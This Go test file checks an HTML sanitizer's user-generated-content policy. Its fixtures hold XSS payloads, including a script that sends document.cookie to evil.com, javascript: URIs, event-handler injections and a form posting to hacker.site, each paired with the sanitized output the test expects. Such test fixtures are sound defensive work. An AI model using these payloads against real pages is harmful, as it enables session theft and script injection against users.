package policies_test

import (
	"bufio"
	"io"
	"strings"
	"testing"

	_ "embed"

	"github.com/empijei/go-html-sanitizer/policies"
	"github.com/empijei/go-html-sanitizer/sanitize"
	"github.com/empijei/tst"
	"github.com/microcosm-cc/bluemonday"
)

var inMisc = `<div id="main-content" onclick="stealSessionCookies()">
  <b>This is safe bold text</b><br>
  
  <script type="text/javascript">
    fetch('http://evil.com/log?c=' + document.cookie);
  </script>

  <img src="https://example.com/valid-image.jpg" onload="alert('XSS 1')" alt="A standard 10 cm x 10 cm image">

  <img src="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' 
          viewBox='0 0 96 96'><rect id='USED' width='50%' height='50%' 
          stroke='red'/><use href='%23USED' x='24' y='24'/></svg>"/>

  <img src="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAUA
          AAAFCAYAAACNbyblAAAAHElEQVQI12P4//8/w38GIAXDIBKE0DHxgljNBAAO
          9TXL0Y4OHwAAAABJRU5ErkJggg==" alt="Red dot">
  
  <img src="javascript:alert('XSS 2')" alt="Malicious source">

  <table border="1" background="javascript:alert('XSS 3')" onmouseover="crashBrowser()">
    <tr>
      <td>Standard cell</td>
      <td>
        <iframe src="http://malware.site/hidden"></iframe>
        Hidden iframe text
      </td>
    </tr>
  </table>

  <ul style="list-style-type: square; background-image: url('javascript:alert(4)')">
    <li>Item one with a <a href="javascript:void(0)" onfocus="alert('XSS 5')">Bad Link</a></li>
    <li>Item two with an <object data="malware.swf"></object></li>
  </ul>

  <form action="http://hacker.site" method="POST">
    Please enter your data: <input type="text" name="secret_data" value="hidden payload">
  </form>

  <custom-element funky-attr="executeBadStuff()">
    Text inside an unknown, unallowed tag.
  </custom-element>
</div>`

func TestUGC(t *testing.T) {
	tst.Go(t)
	ugcp := policies.UserGeneratedContent()
	got := ugcp.SanitizeString(inMisc)
	want := `<div id="user-content-main-content">
<b>This is safe bold text</b><br/>
<img src="https://example.com/valid-image.jpg" alt="A standard 10 cm x 10 cm image" crossorigin="anonymous"/>
<img src="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAUA
AAAFCAYAAACNbyblAAAAHElEQVQI12P4//8/w38GIAXDIBKE0DHxgljNBAAO
9TXL0Y4OHwAAAABJRU5ErkJggg==" alt="Red dot" crossorigin="anonymous"/>
<table>
<tbody><tr>
<td>Standard cell</td>
<td>
Hidden iframe text
</td>
</tr>
</tbody></table>
<ul>
<li>Item one with a Bad Link</li>
<li>Item two with an </li>
</ul>
Please enter your data: 
Text inside an unknown, unallowed tag.
</div>
`
	tst.Is(want, stripWhitespace(got), t)
}

func TestUGCGeneratedPayloads(t *testing.T) {
	tst.Go(t)
	ugcp := policies.UserGeneratedContent()
	ugcp.ModifyAttributes = nil
	ugcp.Must = nil

	t.Run("simple onerror", func(t *testing.T) {
		got := ugcp.SanitizeString(`<img src=x onerror="alert(1)">`)
		tst.Is(`<img src="x"/>`, got, t)
	})

	t.Run("javascript protocol in href", func(t *testing.T) {
		got := ugcp.SanitizeString(`<a href="javascript:alert(1)">Click me</a>`)
		tst.Is(`<a>Click me</a>`, got, t)
	})

	t.Run("script tag removal", func(t *testing.T) {
		got := ugcp.SanitizeString(`<script>alert(1)</script>`)
		tst.Is(``, got, t)
	})

	t.Run("svg onload", func(t *testing.T) {
		got := ugcp.SanitizeString(`<svg/onload=alert(1)>`)
		tst.Is(``, got, t)
	})

	t.Run("encoded javascript protocol", func(t *testing.T) {
		got := ugcp.SanitizeString(`<a href="&#106;avascript:alert(1)">Click</a>`)
		tst.Is(`<a>Click</a>`, got, t)
	})

	t.Run("malformed tag", func(t *testing.T) {
		got := ugcp.SanitizeString(`<img src=x onerror=alert(1) //`)
		tst.Is(``, got, t)
	})

	t.Run("onclick handler", func(t *testing.T) {
		got := ugcp.SanitizeString(`<div utton onclick="alert(1)">Click</div>)`)
		tst.Is(`<div>Click</div>)`, got, t)
	})
}

func TestUGCCriticalRegressions(t *testing.T) {
	tst.Go(t)
	ugcp := policies.UserGeneratedContent()

	t.Run("duplicate rel attributes cannot bypass rel enforcement", func(t *testing.T) {
		got := ugcp.SanitizeString(`<a href="https://example.com" rel="opener" rel="x">link</a>`)
		tst.Is(`<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">link</a>`, got, t)
	})

	t.Run("invalid or malformed rel values cannot strip required defaults", func(t *testing.T) {
		cases := []struct {
			name string
			in   string
			want string
		}{
			{
				name: "unknown token",
				in:   `<a href="https://example.com" rel="invalid">link</a>`,
				want: `<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">link</a>`,
			},
			{
				name: "whitespace only",
				in:   `<a href="https://example.com" rel="   ">link</a>`,
				want: `<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">link</a>`,
			},
			{
				name: "opener token stripped",
				in:   `<a href="https://example.com" rel="opener">link</a>`,
				want: `<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">link</a>`,
			},
			{
				name: "mixed valid and invalid tokens",
				in:   `<a href="https://example.com" rel="  external invalid NOFOLLOW  ">link</a>`,
				want: `<a href="https://example.com" rel="external NOFOLLOW noreferrer ugc" target="_blank">link</a>`,
			},
			{
				name: "excessive repeated tokens",
				in:   `<a href="https://example.com" rel="` + strings.Repeat("external ", 40) + `">link</a>`,
				want: `<a href="https://example.com" rel="external nofollow noreferrer ugc" target="_blank">link</a>`,
			},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				tst.Is(tc.want, ugcp.SanitizeString(tc.in), t)
			})
		}
	})

	t.Run("duplicate href and target attributes respect first attribute", func(t *testing.T) {
		got := ugcp.SanitizeString(`<a href="https://example.com" href="/relative">ext</a>`)
		tst.Is(`<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">ext</a>`, got, t)

		got = ugcp.SanitizeString(`<a href="/relative" href="https://example.com">rel</a>`)
		tst.Is(`<a href="/relative" rel="nofollow noreferrer ugc">rel</a>`, got, t)

		got = ugcp.SanitizeString(`<a href="https://example.com" target="_top" target="_self">ext</a>`)
		tst.Is(`<a href="https://example.com" target="_blank" rel="nofollow noreferrer ugc">ext</a>`, got, t)
	})

	t.Run("svg void element with children does not wipe document", func(t *testing.T) {
		got := ugcp.SanitizeString(`<p>before</p><svg><br>x</br></svg><p>after</p>`)
		tst.Is(`<p>before</p><p>after</p>`, got, t)
	})
}

func TestUGCHighRegressions(t *testing.T) {
	tst.Go(t)
	ugcp := policies.UserGeneratedContent()

	t.Run("protocol-relative and whitespace-padded URLs rejected", func(t *testing.T) {
		tst.Is(`link`, ugcp.SanitizeString(`<a href="//example.com/path">link</a>`), t)
		tst.Is(`link`, ugcp.SanitizeString(`<a href="///example.com/path">link</a>`), t)
		tst.Is(`link`, ugcp.SanitizeString(`<a href="  https://example.com/path  ">link</a>`), t)
		tst.Is(`link`, ugcp.SanitizeString(`<a href="&#9;https://example.com/path">link</a>`), t)
		tst.Is(``, ugcp.SanitizeString(`<img src="//example.com/img.png">`), t)
		tst.Is(`<a href="/local/path" rel="nofollow noreferrer ugc">ok</a>`, ugcp.SanitizeString(`<a href="/local/path">ok</a>`), t)
	})

	t.Run("DOM clobbering IDs and map names are prefixed idempotently", func(t *testing.T) {
		in := `<a id="location" href="https://example.com">x</a><map name="cookie"><area href="https://example.com" shape="default"></map><img src="https://example.com/a.png" usemap="#cookie"><table><tbody><tr><th id="h1">H</th><td headers="h1">D</td></tr></tbody></table>`
		first := ugcp.SanitizeString(in)
		want := `<a id="user-content-location" href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">x</a><map name="user-content-cookie"><area href="https://example.com" shape="default" rel="nofollow noreferrer ugc" target="_blank"/></map><img src="https://example.com/a.png" usemap="#user-content-cookie" crossorigin="anonymous"/><table><tbody><tr><th id="user-content-h1">H</th><td headers="user-content-h1">D</td></tr></tbody></table>`
		tst.Is(want, first, t)
		// Second pass must be idempotent (no double prefix).
		tst.Is(want, ugcp.SanitizeString(first), t)
	})

	t.Run("UserGeneratedContent policies do not share mutable inner maps", func(t *testing.T) {
		p1 := policies.UserGeneratedContent()
		p2 := policies.UserGeneratedContent()

		// Mutate p1's global and image attribute maps aggressively.
		p1.Allow[sanitize.AllTags]["data-custom"] = nil
		p1.Allow["img"]["data-img"] = nil
		delete(p1.Allow, "a")
		delete(p1.Allow, "img")

		// Deleting tags from p1.Allow disables them even though they remain in p1.Must.
		tst.Is(`link`, p1.SanitizeString(`<a href="https://example.com">link</a><img src="https://example.com/a.png">`), t)

		// p2 must remain completely unaffected.
		got := p2.SanitizeString(`<p data-custom="x">hi</p><img src="https://example.com/a.png" data-img="y">`)
		tst.Is(`<p>hi</p><img src="https://example.com/a.png" crossorigin="anonymous"/>`, got, t)
	})

	t.Run("modifier helpers auto-allow enforced attributes", func(t *testing.T) {
		p := &sanitize.Policy{
			Allow: sanitize.Filter{
				"iframe": {"src": nil, "srcdoc": nil},
				"video":  {"src": nil},
			},
			URIs: policies.NewURIs(),
		}
		// Notice "sandbox" and "crossorigin" were not manually added to Allow.
		policies.AddIFrameSandbox(p, policies.SandboxAllowForms)
		policies.AddAttributeCrossOrigin(p)

		got := p.SanitizeString(`<iframe src="https://example.com" srcdoc="<b>x</b>"></iframe><video src="https://example.com/v.mp4"></video>`)
		tst.Is(`<iframe src="https://example.com" sandbox="allow-forms"></iframe><video src="https://example.com/v.mp4" crossorigin="anonymous"></video>`, got, t)
	})

	t.Run("meter accepts decimal floats and rejects unicode numerals", func(t *testing.T) {
		tst.Is(`<meter value="0.5"></meter>`, ugcp.SanitizeString(`<meter value="0.5"></meter>`), t)
		tst.Is(`<meter></meter>`, ugcp.SanitizeString(`<meter value="Ⅻ"></meter>`), t)
	})
}

func BenchmarkUGC_Sanitize(b *testing.B) {
	ugcp := policies.UserGeneratedContent()
	in := strings.NewReader(inMisc)
	b.ResetTimer()
	for b.Loop() {
		got := ugcp.Sanitize(io.Discard, in)
		_ = got
		in.Reset(inMisc)
	}
}

func stripWhitespace(input string) string {
	var result strings.Builder
	scanner := bufio.NewScanner(strings.NewReader(input))
	for scanner.Scan() {
		line := strings.TrimLeft(scanner.Text(), " \n\t\v\f\r")
		if line == "" {
			continue
		}
		result.WriteString(line)
		result.WriteRune('\n')
	}

	return result.String()
}

func TestAttributeModifiers(t *testing.T) {
	tst.Go(t)
	p := &sanitize.Policy{
		Allow: map[sanitize.TagName]map[sanitize.AttributeName]sanitize.AttributeFilter{
			"iframe": {"src": nil, "sandbox": nil},
			"a":      {"href": nil, "rel": nil, "target": nil},
		},
		URIs: policies.NewURIs(),
	}

	policies.AddIFrameSandbox(p, policies.SandboxAllowForms)
	policies.AddAttributeRel(p)
	policies.AddAttributeTarget(p)

	in := `<a href="https://trusted.dev/1" rel="custom noopener noreferrer">text</a>
<a href="https://trusted.dev/2" target="bad">text</a>
<iframe src="https://alsotrusted.org/3" sandbox="allow-downloads"></iframe>
<iframe src="https://alsotrusted.org/4"></iframe>
<iframe src="https://alsotrusted.org/5" sandbox="allow-forms"></iframe>
`
	got := p.SanitizeString(in)
	want := `<a href="https://trusted.dev/1" rel="custom noopener noreferrer nofollow ugc" target="_blank">text</a>
<a href="https://trusted.dev/2" target="_blank" rel="nofollow noreferrer ugc">text</a>
<iframe src="https://alsotrusted.org/3" sandbox="allow-forms"></iframe>
<iframe src="https://alsotrusted.org/4" sandbox="allow-forms"></iframe>
<iframe src="https://alsotrusted.org/5" sandbox="allow-forms"></iframe>
`
	tst.Is(want, stripWhitespace(got), t)
}

var (
	//go:embed testdata/html.spec.whatwg.org_index.html
	massiveHTML string
	//go:embed testdata/thebestmotherfucking.website_index.html
	mediumHTML string
	//go:embed testdata/generated.html
	smallHTML string
)

func BenchmarkReal(b *testing.B) {
	realBenchmark := func(b *testing.B, subj func(io.Reader), src string) {
		b.SetBytes(int64(len(src)))
		b.ReportAllocs()
		b.ResetTimer()
		in := strings.NewReader(src)
		for b.Loop() {
			subj(in)
			in.Reset(src)
		}
		b.StopTimer()
		msPerOp := float64(b.Elapsed().Milliseconds()) / float64(b.N)
		b.ReportMetric(msPerOp, "ms/op")
	}

	b.Run("large", func(b *testing.B) {
		ugcp := policies.UserGeneratedContent()
		realBenchmark(b, func(in io.Reader) {
			_ = ugcp.Sanitize(io.Discard, in)
		}, massiveHTML)
	})

	b.Run("large BM", func(b *testing.B) {
		ugcp := bluemonday.UGCPolicy()
		realBenchmark(b, func(in io.Reader) {
			_ = ugcp.SanitizeReaderToWriter(in, io.Discard)
		}, massiveHTML)
	})

	b.Run("medium", func(b *testing.B) {
		ugcp := policies.UserGeneratedContent()
		realBenchmark(b, func(in io.Reader) {
			_ = ugcp.Sanitize(io.Discard, in)
		}, mediumHTML)
	})

	b.Run("medium BM", func(b *testing.B) {
		ugcp := bluemonday.UGCPolicy()
		realBenchmark(b, func(in io.Reader) {
			_ = ugcp.SanitizeReaderToWriter(in, io.Discard)
		}, mediumHTML)
	})

	b.Run("small", func(b *testing.B) {
		ugcp := policies.UserGeneratedContent()
		realBenchmark(b, func(in io.Reader) {
			_ = ugcp.Sanitize(io.Discard, in)
		}, smallHTML)
	})

	b.Run("small BM", func(b *testing.B) {
		ugcp := bluemonday.UGCPolicy()
		realBenchmark(b, func(in io.Reader) {
			_ = ugcp.SanitizeReaderToWriter(in, io.Discard)
		}, smallHTML)
	})
}
